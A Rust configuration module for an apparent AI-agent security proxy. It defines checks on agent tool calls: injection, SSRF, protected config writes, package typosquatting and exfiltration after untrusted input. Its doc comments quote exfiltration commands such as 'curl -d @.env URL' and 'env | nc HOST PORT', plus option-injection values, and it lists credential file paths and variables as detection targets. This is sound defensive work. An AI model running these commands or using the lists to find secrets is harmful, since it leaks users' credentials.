//! `tool_guard` section: policy for tool definitions in requests and tool
//! calls in responses (D51 allowlist/argument validation, D52 argument SSRF,
//! D53 argument injection patterns, D55 call limits, D56 decoy tools,
//! D89 definition pinning, D90 name hygiene, D116 session taint, D117
//! lethal trifecta).
//!
//! Field names below are a contract shared by the request path and the
//! response path: add fields freely, do not rename or remove them.

use serde::{Deserialize, Serialize};

/// What to do when a check fires.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum GuardAction {
    Off,
    Alert,
    #[default]
    Block,
}

/// A tool whose definition is pinned by the operator.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct PinnedTool {
    pub name: String,
    /// Hex SHA-256 of the canonical definition (see the request path docs).
    pub sha256: String,
}

/// `tool_guard.config_write_guard` (D91): tool calls that write to agent
/// configuration, instruction or auto-executed hook files (`AGENTS.md`,
/// `.vscode/settings.json`, `.cursor/mcp.json`, `.git/hooks/*`, CI
/// workflows, shell rc files, ...). Reads are never blocked.
///
/// Patterns are path globs matched case-insensitively against the
/// normalized path, on whole `/`-separated segments at the END of the
/// path: `*`/`?` inside a segment, `**` any number of segments, a trailing
/// `/` means everything under that directory. `AGENTS.md` matches
/// `AGENTS.md` and `a/b/agents.md` but not `docs/agents.md.bak`;
/// `.github/workflows/` matches every file under any `.github/workflows`.
///
/// Also flagged: glob, variable-built and 8.3 short-name targets that could
/// name a protected path, links to protected paths, writes under links
/// created earlier in the conversation, and protected writes inside
/// scripts written for later execution or run from an earlier write
/// (`toolguard.config_write.staged`). `allow_patterns` apply to all of
/// them (for a glob target: when an allow pattern covers its text).
///
/// Two tiers: files that grant an agent permissions, start programs on
/// their own or persist outside the repository (`.vscode/settings.json`,
/// `.vscode/tasks.json`, `.cursor/mcp.json`, `.claude/**`, `.mcp.json`,
/// `.git/hooks/*`, `.git/config`, shell rc files, cron, `authorized_keys`,
/// launch agents, operator `extra_patterns`) follow `action`; project
/// files coding agents routinely write and that reach a reviewed diff
/// before they run (`AGENTS.md`, `CLAUDE.md`, `.cursor/rules/*`, CI
/// workflows, `.husky/*`, `.pre-commit-config.yaml`, `.npmrc`,
/// `.vscode/launch.json`, `package.json` install scripts) follow
/// `routine_action`.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ConfigWriteGuardConfig {
    /// High-risk targets: `block` (default), `alert` or `off` (`off`
    /// turns the whole guard off).
    #[serde(default = "d_block")]
    pub action: GuardAction,
    /// Routine targets: `alert` (default), `block` (the 0.1.0
    /// behaviour) or `off`.
    #[serde(default = "d_alert")]
    pub routine_action: GuardAction,
    /// Extra protected paths on top of the built-in list.
    #[serde(default)]
    pub extra_patterns: Vec<String>,
    /// Paths the agent may write although a built-in or extra pattern
    /// matches (e.g. `AGENTS.md` in a repo that lets the agent edit it).
    #[serde(default)]
    pub allow_patterns: Vec<String>,
}

impl Default for ConfigWriteGuardConfig {
    fn default() -> Self {
        Self {
            action: GuardAction::Block,
            routine_action: GuardAction::Alert,
            extra_patterns: Vec::new(),
            allow_patterns: Vec::new(),
        }
    }
}

/// `tool_guard.packages` (D97): packages a tool call installs, or runs,
/// from a package registry by name: `pip install`, `uv add`, `poetry
/// add`, `pipx`, `npm|pnpm|yarn|bun add|install`, `npx`, `pnpm dlx`,
/// `bunx`, `uvx`, `cargo add|install`, `go get|install`, `gem install`,
/// `composer require`, `dotnet add package`, ... in a command line, in
/// code the call runs and behind wrappers (`sudo`, `env`, `sh -c`,
/// `docker exec`, `xargs`).
///
/// Names are compared with bundled lists of the most downloaded packages
/// of PyPI, npm and crates.io (`crates/shield-proxy/data/`); Go modules,
/// RubyGems, Packagist and NuGet have no list here, and for them only
/// `allowed` makes a package known (`require_known`). Popular is not
/// vetted: a popular package is only never taken for a lookalike, and
/// counts as known.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct PackageTrustConfig {
    /// A package that is neither popular nor in `allowed` and whose name
    /// is close to a popular package of the same registry
    /// (`toolguard.package_typosquat`, any session): a letter added,
    /// dropped, doubled, swapped with the next one or replaced by a
    /// neighbouring or look-alike one; `-`, `_`, `.` and case; look-alike
    /// letters (`rn` for `m`, `0` for `o`, `1` for `l`); an added or
    /// dropped `python-`, `py-`, `-py`, `node-`, `-js`, `rust_` or `_rs`.
    /// An npm name in a scope close to the scope of a popular package
    /// counts too (`@typess/node`). Evidence names the registry, the
    /// program, the package and the popular one, never the command.
    #[serde(default = "d_alert")]
    pub typosquat: GuardAction,
    /// A call that points a package manager at a place outside
    /// `approved_sources` and the registries of the package managers
    /// themselves (`toolguard.package_source`, any session): a package
    /// installed from a URL, from a repository (`git+https://...`,
    /// `github:user/repo`, `cargo install --git`) or from a file the call
    /// downloaded; an index or registry (`--index-url`, `--registry`,
    /// `npm config set registry`, `PIP_INDEX_URL`, `GOPROXY`, ..., also
    /// written to `.npmrc`, `pip.conf`, `pyproject.toml`, requirements
    /// files, `.cargo/config.toml`, `nuget.config` and the like); an extra
    /// index (`--extra-index-url`), where a name on both indexes can come
    /// from either (dependency confusion); a proxy (`npm_config_https_proxy`,
    /// `--proxy`, yarn `httpsProxy`); a certificate authority of the call's
    /// choosing (`cafile`, `caFilePath`; never approved); TLS or checksum
    /// verification turned off (`--trusted-host`, `GOSUMDB=off`,
    /// `strict-ssl false`).
    /// Evidence names the registry, the kind of place and the program or
    /// file, never the place.
    #[serde(default = "d_alert")]
    pub source: GuardAction,
    /// Places packages may come from besides the registries of the package
    /// managers (pypi.org, registry.npmjs.org, crates.io, proxy.golang.org,
    /// rubygems.org, packagist.org, api.nuget.org and their file hosts):
    /// hosts (`pypi.example.com`, `*.example.com`), optionally with a port
    /// and a path prefix of whole segments (`github.com/acme`), as
    /// `approved_transfer_hosts` takes them. A separate list: those are
    /// places data may go to, these places code may come from. Turning
    /// verification off is approved for the hosts of this list alone.
    #[serde(default)]
    pub approved_sources: Vec<String>,
    /// Strict mode, off by default: a package installed by name that is
    /// neither among the popular packages of its registry (an npm package
    /// in the scope of a popular one counts as popular) nor in `allowed`
    /// (`toolguard.package_unknown`, any session), lookalike or not. So
    /// is one whose name the call does not spell out (`pip install
    /// "$PKG"`), and a call with installs that is longer or more deeply
    /// nested than is read. Evidence names the registry, the program and
    /// the packages, never the command.
    #[serde(default = "d_off")]
    pub require_known: GuardAction,
    /// The same checks on the install commands in the code of a model's
    /// text answer (Markdown code blocks and inline code; a user may run
    /// them), as alerts with evidence `answer: ...`: `alert` (the default)
    /// or `off`.
    #[serde(default = "d_alert")]
    pub answers: GuardAction,
    /// Packages never judged, per registry: names or globs (`*`, `?`),
    /// npm scopes (`@acme/*`), Go module path prefixes
    /// (`example.com/acme/*`). Compared as the registry compares names:
    /// case-insensitively; for PyPI `-`, `_` and `.` are the same, for
    /// crates.io `-` and `_`.
    #[serde(default)]
    pub allowed: PackageAllowlist,
}

impl Default for PackageTrustConfig {
    fn default() -> Self {
        Self {
            typosquat: GuardAction::Alert,
            source: GuardAction::Alert,
            approved_sources: Vec::new(),
            require_known: GuardAction::Off,
            answers: GuardAction::Alert,
            allowed: PackageAllowlist::default(),
        }
    }
}

impl PackageTrustConfig {
    /// The entries of `approved_sources` that parse (validation refuses a
    /// configuration with one that does not).
    pub fn approved_source_destinations(&self) -> Vec<TransferDestination> {
        let parsed = self.approved_sources.iter();
        parsed
            .filter_map(|d| TransferDestination::parse(d).ok())
            .collect()
    }
}

/// `tool_guard.packages.allowed`: the entries of each registry.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct PackageAllowlist {
    #[serde(default)]
    pub pypi: Vec<String>,
    #[serde(default)]
    pub npm: Vec<String>,
    #[serde(default)]
    pub crates: Vec<String>,
    #[serde(default)]
    pub go: Vec<String>,
    #[serde(default)]
    pub rubygems: Vec<String>,
    #[serde(default)]
    pub packagist: Vec<String>,
    #[serde(default)]
    pub nuget: Vec<String>,
}

impl PackageAllowlist {
    /// Each registry's key (`pypi`, `npm`, `crates`, `go`, `rubygems`,
    /// `packagist`, `nuget`) with its entries.
    pub fn lists(&self) -> [(&'static str, &[String]); 7] {
        [
            ("pypi", &self.pypi),
            ("npm", &self.npm),
            ("crates", &self.crates),
            ("go", &self.go),
            ("rubygems", &self.rubygems),
            ("packagist", &self.packagist),
            ("nuget", &self.nuget),
        ]
    }

    /// No registry has an entry.
    pub fn is_empty(&self) -> bool {
        self.lists().iter().all(|(_, l)| l.is_empty())
    }
}

/// Why `p` is not a usable entry of `tool_guard.packages.allowed` (`None`
/// = fine). An entry of wildcards and separators alone would take every
/// package of a registry out of the checks.
fn bad_package_pattern(p: &str) -> Option<&'static str> {
    if p.is_empty() {
        return Some("must not be empty");
    }
    if p.len() > 214 {
        return Some("is longer than 214 bytes");
    }
    if !p
        .bytes()
        .all(|c| c.is_ascii_alphanumeric() || b"._~+@/-*?".contains(&c))
    {
        return Some("must be a package name or glob ([A-Za-z0-9._~+@/-] plus * and ?)");
    }
    if !p.bytes().any(|c| c.is_ascii_alphanumeric()) {
        return Some("must contain a letter or a digit, not only wildcards");
    }
    None
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ToolGuardConfig {
    #[serde(default = "d_true")]
    pub enabled: bool,
    /// Response calls a tool that the request did not declare (D51).
    #[serde(default = "d_block")]
    pub undeclared_tool_calls: GuardAction,
    /// Response tool-call arguments must be a JSON object that satisfies the
    /// declared parameter schema's `required` keys and basic types (D51);
    /// numeric / boolean strings (`"10"`, `"true"`) pass for numeric /
    /// boolean parameters. Default `alert`: the tool runtime rejects bad
    /// arguments itself, and blocking only aborts the agent's turn.
    #[serde(default = "d_alert")]
    pub invalid_arguments: GuardAction,
    /// URLs in tool-call arguments that point to loopback, private,
    /// link-local or metadata addresses (literal IPs and well-known names) (D52).
    /// File content written by the call (`content`, `new_str`, `patch`,
    /// ...) is not scanned. Default `alert`: agents routinely `curl
    /// localhost` their own dev server.
    #[serde(default = "d_alert")]
    pub private_url_arguments: GuardAction,
    /// Command / SQL / path traversal patterns in tool-call arguments (D53).
    #[serde(default = "d_alert")]
    pub injection_arguments: GuardAction,
    /// A tool-call argument that holds one value starts with a command-line
    /// option (`--yolo`, `--upload-pack=...`, `-oProxyCommand=...`, `-e`)
    /// (D53, CWE-88): a tool that hands the value to a program gives that
    /// program an option it never meant to take. One value: a string whose
    /// key names one (`model`, `name`, `ref`, `branch`, `path`, `url`,
    /// `id`, ...: `model_name`, `repo_url` too), or a string the declared
    /// schema gives without free-text meaning. Free text, code, commands,
    /// file content, sort keys and arguments that hold options or argument
    /// lists (`args`, `flags`, `options`) are not judged, nor negative
    /// numbers, `-` and values the schema lists in an `enum`.
    #[serde(default = "d_alert")]
    pub option_injection: GuardAction,
    /// Max tool calls in one response (D55).
    #[serde(default = "d_max_calls")]
    pub max_tool_calls_per_response: u32,
    /// What to do when a response exceeds `max_tool_calls_per_response` (D55).
    #[serde(default = "d_block")]
    pub max_tool_calls_action: GuardAction,
    /// Treat any response tool call as undeclared when the request declared
    /// no tools at all (and no `tool_choice`). Off by default because some
    /// model servers inject server-side tools; requests that declare tools
    /// are always checked against their declaration (D51).
    #[serde(default)]
    pub require_declared_tools: bool,
    /// Max assistant tool-call rounds already present in the request
    /// conversation (agent loop depth) (D55).
    #[serde(default = "d_max_rounds")]
    pub max_tool_rounds: u32,
    /// What to do when a request exceeds `max_tool_rounds`. Default
    /// `alert`: long agent sessions are normal work, and the conversation
    /// cannot get shorter, so a block would end the session for good.
    #[serde(default = "d_alert")]
    pub max_tool_rounds_action: GuardAction,
    /// Max tools declared in one request.
    #[serde(default = "d_max_tools")]
    pub max_tools_declared: u32,
    /// Duplicate tool names in one request (D90).
    #[serde(default = "d_block")]
    pub duplicate_tool_names: GuardAction,
    /// Tool names outside `[A-Za-z0-9_.-]` / mixed scripts / confusables (D90).
    #[serde(default = "d_block")]
    pub confusable_tool_names: GuardAction,
    /// First-seen pinning of tool definitions per principal: a later change
    /// of description/parameters for the same name fires (D89).
    #[serde(default = "d_alert")]
    pub definition_change: GuardAction,
    /// Operator-pinned definitions; a mismatch is always blocked (D89).
    #[serde(default)]
    pub pinned: Vec<PinnedTool>,
    /// Inject a decoy tool into requests that declare tools; a call to it
    /// is a confirmed injection (D56). Off by default (changes requests).
    #[serde(default)]
    pub decoy_tool: bool,
    /// Tools that read internal/confidential data (database queries, file
    /// or mailbox reads, CRM lookups): names or globs (`*`, `?`), matched
    /// ASCII-case-insensitively (D117).
    #[serde(default)]
    pub private_data_tools: Vec<String>,
    /// Tools that can send data out of the organization (HTTP fetch, email
    /// send, webhooks, browser navigation, uploads): names or globs (D117).
    #[serde(default)]
    pub external_comm_tools: Vec<String>,
    /// Tools whose results carry content from outside (web fetch/search,
    /// inbound email, RAG retrieval): names or globs. Their results taint
    /// the session (D116).
    #[serde(default)]
    pub untrusted_input_tools: Vec<String>,
    /// Classify tools that no operator list names by a small built-in list
    /// of common names (`web_search`, `fetch`, `send_email`, `db_query`,
    /// ...). A tool named in any operator list gets exactly the classes of
    /// the lists naming it (D116/D117).
    #[serde(default = "d_true")]
    pub capability_heuristics: bool,
    /// Count a tool call that reads credentials as access to private data
    /// in the session-flow checks (D116/D117):
    /// * its arguments name a credentials file (`.env`,
    ///   `~/.ssh/id_ed25519`, `~/.aws/credentials`, ...:
    ///   [`HEURISTIC_CREDENTIAL_FILES`]);
    /// * it reads a directory of such files as a whole (`tar czf k.tgz
    ///   ~/.ssh`, `grep -r KEY ~/.aws`: [`HEURISTIC_CREDENTIAL_DIRS`]), or
    ///   archives or copies a home directory or `/`;
    /// * it prints the environment or a variable that holds a credential
    ///   (`printenv`, `echo $GITHUB_TOKEN`, `print(os.environ)`:
    ///   [`HEURISTIC_CREDENTIAL_VARIABLES`]);
    /// * it runs a command that prints a credential (`gh auth token`,
    ///   `kubectl get secret db -o yaml`:
    ///   [`HEURISTIC_CREDENTIAL_COMMANDS`]).
    ///
    /// It goes by what is read: the tool's name, the three lists and
    /// `capability_heuristics` change nothing.
    /// Such a call raises nothing by itself; it is the private-data part of
    /// `lethal_trifecta`.
    ///
    /// A call that sends what it reads of these to another machine itself
    /// (`curl -d @.env URL`, `env | nc HOST PORT`, `scp -r ~/.ssh HOST:`,
    /// code that posts the content of the file) is an external call that
    /// carries private data, whatever its tool is classed as: in a session
    /// that holds untrusted content it is a `lethal_trifecta`. A credential
    /// that logs in (`-u`, an `Authorization` header, `ssh -i`) is not
    /// data, and a destination on the machine itself is none.
    #[serde(default = "d_true")]
    pub credential_files_private: bool,
    /// A response calls an external-communication tool in a session that
    /// both holds untrusted content and accessed private data (D117).
    /// Applies when the call's arguments can carry data out (free text,
    /// bodies, headers, URLs with data in query / path / subdomain); a
    /// call whose arguments are only URLs without data and short options
    /// (reading docs with `fetch`) is reported as an alert.
    /// A call of any tool that itself sends the credentials it reads to
    /// another machine counts as such a call (`credential_files_private`).
    #[serde(default = "d_block")]
    pub lethal_trifecta: GuardAction,
    /// A response calls an external-communication tool in a session that
    /// holds untrusted content but has not accessed private data (D116).
    #[serde(default = "d_alert")]
    pub tainted_external_calls: GuardAction,
    /// In a session that holds untrusted content (D116), a call of a tool
    /// that can send data out — classed external, or any tool not classed
    /// private-data only — carries sensitive personal attributes: an
    /// argument named for one (`age`, `date_of_birth`, `gender`,
    /// `income_bracket`, `salary`, `credit_score`, `diagnosis`,
    /// `disability`, `religion`, `political_party`, `union_membership`,
    /// `sexual_orientation`, `criminal_record`, `ethnicity`,
    /// `biometric_data`, `genetic_data`, Korean names such as `나이`,
    /// `성별`, `연봉`) with a value, also as a form field (`{"name":
    /// "Age", "value": "34"}`). A document the agent read can ask for them
    /// as required fields. Empty values and placeholders (`unknown`,
    /// `{{age}}`), type names (`"age": "integer"`) and JSON schemas the
    /// call defines do not count. Evidence lists the categories, never the
    /// values.
    #[serde(default = "d_alert")]
    pub sensitive_attributes: GuardAction,
    /// Tools that take such attributes by design (an HR or a health record
    /// system): `sensitive_attributes` does not judge their calls. Tool
    /// names or globs, matched like `private_data_tools`.
    #[serde(default)]
    pub sensitive_attributes_allowed_tools: Vec<String>,
    /// Writes to agent config / instruction / hook files (D91).
    #[serde(default)]
    pub config_write_guard: ConfigWriteGuardConfig,
    /// Count a call that sends the working tree or its history to another
    /// machine as an external call that carries private data (D117),
    /// whatever its tool is classed as:
    /// * `git push` to a URL, or to a remote that the conversation added or
    ///   pointed elsewhere (`git remote add` / `set-url`, `git config
    ///   remote.NAME.url`, `-c remote.NAME.url=...`,
    ///   `url.BASE.insteadOf`), also `git -C DIR push`; `gh repo create
    ///   --push`;
    /// * an archive of the repository (`git bundle create`, `git archive`,
    ///   `git format-patch --stdout`, `tar` / `zip` of the working
    ///   directory or `.git`) that the call, or a later one, uploads or
    ///   pipes to a program that sends it (`curl`, `nc`, `ssh`, ...);
    /// * a copy of the working directory to another host or to cloud
    ///   storage (`scp -r`, `rsync`, `aws s3 cp|sync`, `gsutil cp|rsync`,
    ///   `az storage blob upload|upload-batch`, `rclone copy|sync`);
    /// * a package publish (`npm publish`, `cargo publish`, `twine
    ///   upload`, `gem push`, ...).
    ///
    /// Pushing to a remote the conversation did not set (`git push origin`)
    /// is ordinary work and not counted. Like a credential a call sends,
    /// such a call is a `lethal_trifecta` in a session that holds untrusted
    /// content, and nothing without it.
    #[serde(default = "d_true")]
    pub repository_private: bool,
    /// Destinations that never count as another machine for
    /// `repository_private`: hosts (`git.example.com`, `*.example.com`),
    /// optionally with a port and a path prefix of whole segments
    /// (`github.com/acme`, `registry.npmjs.org`, `s3://acme-backups`). A
    /// scheme and user information in an entry are ignored.
    #[serde(default)]
    pub approved_transfer_hosts: Vec<String>,
    /// A call points a git remote at a destination outside
    /// `approved_transfer_hosts` (`git remote add` / `set-url`, `git config
    /// remote.NAME.url`, `gh repo create --source`) or pushes straight to
    /// one, in any session. Only while the list is set.
    #[serde(default = "d_alert")]
    pub unapproved_remote: GuardAction,
    /// Packages tool calls install (D97, [`PackageTrustConfig`]).
    #[serde(default)]
    pub packages: PackageTrustConfig,
}

/// Capability classes of one tool (D116/D117).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub struct ToolCapabilities {
    pub private_data: bool,
    pub external_comm: bool,
    pub untrusted_input: bool,
}

impl ToolCapabilities {
    pub fn any(&self) -> bool {
        self.private_data || self.external_comm || self.untrusted_input
    }
}

/// Built-in name patterns for `capability_heuristics`, in snake_case; a
/// tool name in another naming style is matched through its snake_case form
/// ([`tool_name_match`]).
///
/// Private data means a store of the organisation's records (databases,
/// mailboxes, CRM, documents). A coding agent's generic file read (`Read`,
/// `view`, `cat`) is not in the list: an agent reads the repository on
/// every turn, and classing it would turn every documentation lookup after
/// a web search into a lethal-trifecta finding. `read_file` and
/// `get_file*` stay classed as they were. What such a tool reads is judged
/// by the file instead: see [`HEURISTIC_CREDENTIAL_FILES`].
pub const HEURISTIC_PRIVATE_DATA_TOOLS: &[&str] = &[
    "db_*",
    "*_db",
    "query_*",
    "*_query",
    "sql*",
    "*_sql",
    "read_file*",
    "file_read*",
    "get_file*",
    "list_files",
    "read_document*",
    "read_email*",
    "read_mail*",
    "get_email*",
    "search_email*",
    "list_emails",
    "*_inbox",
    "get_customer*",
    "lookup_customer*",
    "crm_*",
];
pub const HEURISTIC_EXTERNAL_COMM_TOOLS: &[&str] = &[
    "send_*",
    "*_send",
    "post_*",
    "upload*",
    "http_*",
    "fetch",
    "fetch_*",
    "web_fetch",
    "fetch_url",
    "open_url",
    "browse*",
    "browser_*",
    "navigate*",
    "*webhook*",
    "curl",
    "wget",
];
pub const HEURISTIC_UNTRUSTED_INPUT_TOOLS: &[&str] = &[
    "web_search",
    "search_web",
    "internet_search",
    "google_search",
    "bing_search",
    "fetch",
    "fetch_*",
    "web_fetch",
    "http_get",
    "browse*",
    "browser_*",
    "scrape*",
    "crawl*",
    "read_email*",
    "read_mail*",
    "get_email*",
    "search_email*",
    "list_emails",
    "*_inbox",
    "retrieve*",
    "rag_*",
];

/// Files that hold credentials: a call whose arguments name one of them
/// counts as access to private data in the session-flow checks (D116/D117),
/// whatever the tool is called (`ToolGuardConfig::credential_files_private`).
/// Path globs matched like `config_write_guard` patterns: on whole trailing
/// segments, case-insensitively, `*` inside a segment, a trailing `**`
/// everything below a directory.
///
/// Kept out, because they are read all the time without holding a secret or
/// because the name says nothing: public keys, certificates and templates
/// ([`HEURISTIC_CREDENTIAL_FILE_EXCEPTIONS`]), `~/.aws/config`,
/// `~/.ssh/config`, `known_hosts`, `azureProfile.json`, `.yarnrc.yml`,
/// `pip.conf`, `.envrc`, `*.env` (`process.env` in code), `*.tfvars`,
/// application settings (`settings.py`, `application.yml`), shell
/// histories.
pub const HEURISTIC_CREDENTIAL_FILES: &[&str] = &[
    // Environment files: where projects keep API keys and passwords.
    ".env",
    ".env.*",
    // SSH private keys: the default names anywhere, every `id_*` in `.ssh`,
    // host keys.
    "id_rsa",
    "id_dsa",
    "id_ecdsa",
    "id_ecdsa_sk",
    "id_ed25519",
    "id_ed25519_sk",
    ".ssh/id_*",
    "ssh_host_*_key",
    // Private keys and key stores by their format.
    "*.pem",
    "*.key",
    "*.ppk",
    "*.p8",
    "*.p12",
    "*.pfx",
    "*.jks",
    "*.keystore",
    "*.keytab",
    // GnuPG secret keys.
    ".gnupg/private-keys-v1.d/**",
    "secring.gpg",
    // AWS: access keys, and the session tokens of `aws sso login`.
    ".aws/credentials",
    ".aws/sso/cache/**",
    ".aws/cli/cache/**",
    // Google Cloud: user tokens (`~/.config/gcloud`, `%APPDATA%/gcloud`)
    // and service-account keys by their usual names.
    "application_default_credentials.json",
    "gcloud/credentials.db",
    "gcloud/access_tokens.db",
    "gcloud/legacy_credentials/**",
    "service-account*.json",
    "service_account*.json",
    "client_secret*.json",
    "credentials.json",
    // Azure CLI token caches.
    ".azure/accesstokens.json",
    ".azure/msal_token_cache.*",
    ".azure/service_principal_entries.*",
    // Kubernetes: client keys and tokens.
    ".kube/config",
    "kubeconfig",
    "*.kubeconfig",
    "etc/kubernetes/*.conf",
    "etc/rancher/k3s/k3s.yaml",
    "serviceaccount/token",
    // Container registries, and the secrets mounted into a container.
    ".docker/config.json",
    ".dockercfg",
    "containers/auth.json",
    "run/secrets/**",
    // Package registries: publish tokens.
    ".npmrc",
    ".pypirc",
    ".cargo/credentials",
    ".cargo/credentials.toml",
    ".gem/credentials",
    ".composer/auth.json",
    ".config/composer/auth.json",
    ".m2/settings.xml",
    ".m2/settings-security.xml",
    ".gradle/gradle.properties",
    // Repository hosts and generic logins.
    ".netrc",
    "_netrc",
    ".git-credentials",
    ".config/git/credentials",
    "gh/hosts.yml",
    "github cli/hosts.yml",
    "glab-cli/config.yml",
    // Other services' command-line tools.
    ".terraform.d/credentials.tfrc.json",
    ".terraformrc",
    ".vault-token",
    ".vault_pass*",
    "rclone.conf",
    ".s3cfg",
    ".boto",
    "wireguard/*.conf",
    "*.ovpn",
    // Database logins.
    ".pgpass",
    "pgpass.conf",
    ".my.cnf",
    ".mylogin.cnf",
    // Logins of coding agents.
    ".claude/.credentials.json",
    ".codex/auth.json",
    ".gemini/oauth_creds.json",
    ".local/share/opencode/auth.json",
    "github-copilot/hosts.json",
    "github-copilot/apps.json",
    // Password stores and system key rings.
    ".password-store/**",
    "*.kdbx",
    "*.keychain",
    "*.keychain-db",
    "library/keychains/**",
    ".local/share/keyrings/**",
    ".local/share/kwalletd/**",
    "microsoft/credentials/**",
    "microsoft/protect/**",
    // Browser login and session stores (Chromium family, Firefox, Safari).
    "login data",
    "login data for account",
    "google/chrome/**/cookies",
    "google-chrome/**/cookies",
    "chromium/**/cookies",
    "microsoft/edge/**/cookies",
    "logins.json",
    "key3.db",
    "key4.db",
    "cookies.sqlite",
    "library/cookies/**",
    // Password hashes, and the environment of a running process.
    "etc/shadow",
    "etc/shadow-",
    "etc/gshadow",
    "etc/master.passwd",
    ".htpasswd",
    "system32/config/sam",
    "system32/config/security",
    "proc/*/environ",
];

/// Names [`HEURISTIC_CREDENTIAL_FILES`] covers that hold no secret:
/// templates of environment files (committed, with placeholders), source
/// files and encrypted vaults named like one, public keys and certificates.
pub const HEURISTIC_CREDENTIAL_FILE_EXCEPTIONS: &[&str] = &[
    ".env.example",
    ".env.sample",
    ".env.template",
    ".env.dist",
    ".env.*.example",
    ".env.*.sample",
    ".env.*.template",
    ".env.*.dist",
    ".env.defaults",
    ".env.schema",
    ".env.vault",
    ".env.d.ts",
    "*.pub",
    "public*.pem",
    "*public.pem",
    "*.pub.pem",
    "public*.key",
    "*public.key",
    "*.pub.key",
    "ca.pem",
    "cacert.pem",
    "ca-*.pem",
    "cert.pem",
    "chain.pem",
    "fullchain.pem",
];

/// Directories whose files are credentials: reading one as a whole (an
/// archive, a recursive copy or search, `find ... -exec` of a reading
/// command) counts like reading its files. Matched like
/// [`HEURISTIC_CREDENTIAL_FILES`].
///
/// Kept out: directories that mostly hold other things next to a login
/// (`~/.claude`, `~/.docker`, `~/.config`, `~/.cargo`, `/etc`).
pub const HEURISTIC_CREDENTIAL_DIRS: &[&str] = &[
    ".ssh",
    ".gnupg",
    ".gnupg/private-keys-v1.d",
    ".aws",
    ".aws/sso",
    ".aws/cli",
    ".azure",
    ".kube",
    ".config/gcloud",
    "appdata/roaming/gcloud",
    ".config/gh",
    ".config/glab-cli",
    ".password-store",
    "run/secrets",
    "run/secrets/kubernetes.io",
    "run/secrets/kubernetes.io/serviceaccount",
    "etc/ssl/private",
    "library/keychains",
    ".local/share/keyrings",
    ".local/share/kwalletd",
    "microsoft/credentials",
    "microsoft/protect",
    // Browser profiles: saved logins and session cookies. Nothing but a
    // browser works in them.
    ".mozilla/firefox",
    "application support/firefox",
    "mozilla/firefox/profiles",
    ".config/google-chrome",
    ".config/chromium",
    "application support/google/chrome",
    "google/chrome/user data",
    "microsoft/edge/user data",
    "library/cookies",
];

/// Names of environment variables whose value is a credential
/// (`ToolGuardConfig::credential_files_private`): printing one counts like
/// reading a credentials file. Globs, case-insensitive, on the whole name.
/// Identifiers are none (`AWS_ACCESS_KEY_ID`, `AWS_PROFILE`).
pub const HEURISTIC_CREDENTIAL_VARIABLES: &[&str] = &[
    "token",
    "*_token",
    "*authtoken",
    "*accesstoken",
    "*secret*",
    "*password*",
    "*passwd*",
    "*passphrase*",
    "*_pass",
    "*_pwd",
    "pgpassword",
    "api_key",
    "apikey",
    "*_api_key",
    "*_apikey",
    "*_access_key",
    "*_private_key",
    "private_key",
    "*_auth_key",
    "*_account_key",
    "*_encryption_key",
    "*_signing_key",
    "*_master_key",
    "openai_key",
    "anthropic_key",
    "*_pat",
    "*_credentials_json",
    "*connection_string",
    "database_url",
    "*_database_url",
    "*_dsn",
];

/// Names [`HEURISTIC_CREDENTIAL_VARIABLES`] covers whose value is the name,
/// the place or a property of a credential.
pub const HEURISTIC_CREDENTIAL_VARIABLE_EXCEPTIONS: &[&str] = &[
    "*_file",
    "*_path",
    "*_dir",
    "*_name",
    "*_arn",
    "*_ttl",
    "*_length",
    "*_enabled",
    "*token_url",
    "*secret_url",
    "*password_url",
    "*_version",
    "*_policy",
    "oldpwd",
];

/// A command whose output is a credential (see
/// [`HEURISTIC_CREDENTIAL_COMMANDS`]).
#[derive(Debug, Clone, Copy)]
pub struct CredentialCommand {
    /// Program names, separated by `|`.
    pub program: &'static str,
    /// Operands that select the form, one after the other (options may
    /// stand before and between them). Globs; `{variable}` is a name of
    /// [`HEURISTIC_CREDENTIAL_VARIABLES`].
    pub words: &'static [&'static str],
    /// One of these options is needed (none: always prints). Globs; an
    /// option with a value is written `-o=yaml`, however it is given.
    pub options: &'static [&'static str],
    /// An operand or option that makes it print no credential.
    pub unless: &'static [&'static str],
}

const fn prints(program: &'static str, words: &'static [&'static str]) -> CredentialCommand {
    prints_with(program, words, &[])
}

const fn prints_with(
    program: &'static str,
    words: &'static [&'static str],
    options: &'static [&'static str],
) -> CredentialCommand {
    CredentialCommand {
        program,
        words,
        options,
        unless: &[],
    }
}

const fn prints_unless(
    program: &'static str,
    words: &'static [&'static str],
    unless: &'static [&'static str],
) -> CredentialCommand {
    CredentialCommand {
        program,
        words,
        options: &[],
        unless,
    }
}

/// Options of `kubectl get` that print what an object holds.
const KUBE_OUTPUT: &[&str] = &[
    "-o=yaml",
    "-o=json*",
    "-o=go-template*",
    "-o=template*",
    "-o=custom-columns*.data*",
    "--output=yaml",
    "--output=json*",
    "--output=go-template*",
    "--output=template*",
    "--template=*",
];

/// Commands that print a credential: running one counts like reading a
/// credentials file (`ToolGuardConfig::credential_files_private`). Forms
/// that only list, check or change something are none (`gh auth status`,
/// `kubectl get secret db`, `aws configure list`), and neither is one whose
/// output goes to another program (`... | docker login
/// --password-stdin`, `"Bearer $(gcloud auth print-access-token)"`).
pub const HEURISTIC_CREDENTIAL_COMMANDS: &[CredentialCommand] = &[
    // Repository hosts.
    prints("gh", &["auth", "token"]),
    prints_with("gh|glab", &["auth", "status"], &["--show-token", "-t"]),
    prints("glab", &["config", "get", "*token"]),
    prints("git", &["credential", "fill"]),
    prints("git", &["credential-*", "get"]),
    prints("git-credential-*", &["get"]),
    prints("docker-credential-*", &["get"]),
    // Cloud providers.
    prints("gcloud", &["auth", "print-*-token"]),
    prints("gcloud", &["auth", "application-default", "print-*-token"]),
    prints("gcloud", &["secrets", "versions", "access"]),
    prints("aws", &["configure", "export-credentials"]),
    prints("aws", &["configure", "get", "*{variable}"]),
